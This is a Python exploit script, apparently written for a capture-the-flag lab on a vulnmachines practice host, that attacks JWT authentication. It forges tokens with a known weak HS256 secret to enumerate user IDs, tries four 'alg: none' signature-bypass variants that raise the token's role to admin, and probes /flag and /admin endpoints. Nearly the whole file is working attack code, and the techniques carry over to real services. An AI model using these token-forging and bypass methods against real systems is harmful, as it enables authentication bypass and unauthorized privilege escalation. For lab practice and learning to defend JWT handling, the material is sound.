#!/usr/bin/env python3
import requests
import json
import jwt
import base64

# Target URL
BASE_URL = "http://hackme2.vulnmachines.com:9010"

# Credentials
USERNAME = "vulnmachines"
PASSWORD = "vulnmachines"

def login():
    """Login and get JWT token"""
    session = requests.Session()
    login_url = f"{BASE_URL}/auth"
    
    login_data = {
        "username": USERNAME,
        "password": PASSWORD
    }
    
    headers = {
        "Content-Type": "application/json"
    }
    
    response = session.post(login_url, json=login_data, headers=headers)
    
    if response.status_code == 200:
        data = response.json()
        return data.get('access_token')
    return None

def decode_jwt(token):
    """Decode JWT without verification"""
    parts = token.split('.')
    header = json.loads(base64.urlsafe_b64decode(parts[0] + '=='))
    payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))
    return header, payload

def test_token(token):
    """Test token against /show endpoint"""
    headers = {
        "Content-Type": "application/json",
        "Authorization": f"JWT {token}"
    }
    
    response = requests.get(f"{BASE_URL}/show", headers=headers)
    return response.text

def challenge1_enumerate_users():
    """Challenge 1: Find weak secret and enumerate users"""
    print("=== Challenge 1: Weak Secret & User Enumeration ===")
    
    # Login
    token = login()
    print(f"[+] Got token: {token}")
    
    header, payload = decode_jwt(token)
    print(f"[+] Payload: {payload}")
    
    # The weak secret from the writeup
    weak_secret = "052850"
    print(f"[+] Using weak secret: {weak_secret}")
    
    # Count users by trying different identity values
    user_count = 0
    for i in range(1, 10):
        # Create new payload with different identity
        new_payload = payload.copy()
        new_payload['identity'] = i
        
        # Create new token
        new_token = jwt.encode(new_payload, weak_secret, algorithm='HS256')
        
        # Test it
        response = test_token(new_token)
        print(f"[*] Testing identity {i}: {response}")
        
        if "User(id=" in response and "does not exist" not in response:
            user_count += 1
            # Extract the actual user ID from response
            if f"User(id='{i}')" in response:
                print(f"[+] User {i} exists!")
        elif "does not exist" in response:
            break
    
    print(f"\n[!] Answer: Weak secret is '{weak_secret}' and there are {user_count} users")
    return weak_secret

def challenge2_algorithm_none():
    """Challenge 2: Algorithm None bypass"""
    print("\n=== Challenge 2: Algorithm None Bypass ===")
    
    # Login
    token = login()
    header, payload = decode_jwt(token)
    
    # Try different approaches for algorithm none
    approaches = [
        # Approach 1: Standard none algorithm
        {
            "header": {"typ": "JWT", "alg": "none"},
            "payload": {**payload, "role": "admin"}
        },
        # Approach 2: Capital NONE
        {
            "header": {"typ": "JWT", "alg": "NONE"},
            "payload": {**payload, "role": "admin"}
        },
        # Approach 3: No alg field
        {
            "header": {"typ": "JWT"},
            "payload": {**payload, "role": "admin"}
        },
        # Approach 4: Empty alg
        {
            "header": {"typ": "JWT", "alg": ""},
            "payload": {**payload, "role": "admin"}
        }
    ]
    
    for i, approach in enumerate(approaches):
        print(f"\n[*] Trying approach {i+1}: {approach['header'].get('alg', 'no alg')}")
        
        # Encode header and payload
        header_b64 = base64.urlsafe_b64encode(json.dumps(approach['header'], separators=(',', ':')).encode()).decode().rstrip('=')
        payload_b64 = base64.urlsafe_b64encode(json.dumps(approach['payload'], separators=(',', ':')).encode()).decode().rstrip('=')
        
        # Create token with no signature
        forged_token = f"{header_b64}.{payload_b64}."
        
        print(f"[*] Forged token: {forged_token}")
        
        # Test it
        response = test_token(forged_token)
        print(f"[*] Response: {response}")
        
        if "admin" in response.lower() and "error" not in response.lower():
            print(f"\n[!] SUCCESS! Algorithm bypass worked!")
            if "flag" in response.lower() or "{" in response:
                print(f"[!] FLAG: {response}")
            return

def challenge3_check():
    """Check for challenge 3"""
    print("\n=== Checking for Challenge 3 ===")
    
    # Try common challenge endpoints
    endpoints = ["/challenge", "/challenge3", "/flag", "/admin", "/api/challenge"]
    
    token = login()
    headers = {
        "Authorization": f"JWT {token}"
    }
    
    for endpoint in endpoints:
        try:
            response = requests.get(f"{BASE_URL}{endpoint}", headers=headers)
            if response.status_code != 404:
                print(f"[+] Found endpoint {endpoint}: {response.text}")
        except:
            pass

def main():
    print("JWT Vulnerability Exploit")
    print(f"Target: {BASE_URL}\n")
    
    # Challenge 1
    weak_secret = challenge1_enumerate_users()
    
    # Challenge 2
    challenge2_algorithm_none()
    
    # Check for Challenge 3
    challenge3_check()

if __name__ == "__main__":
    main()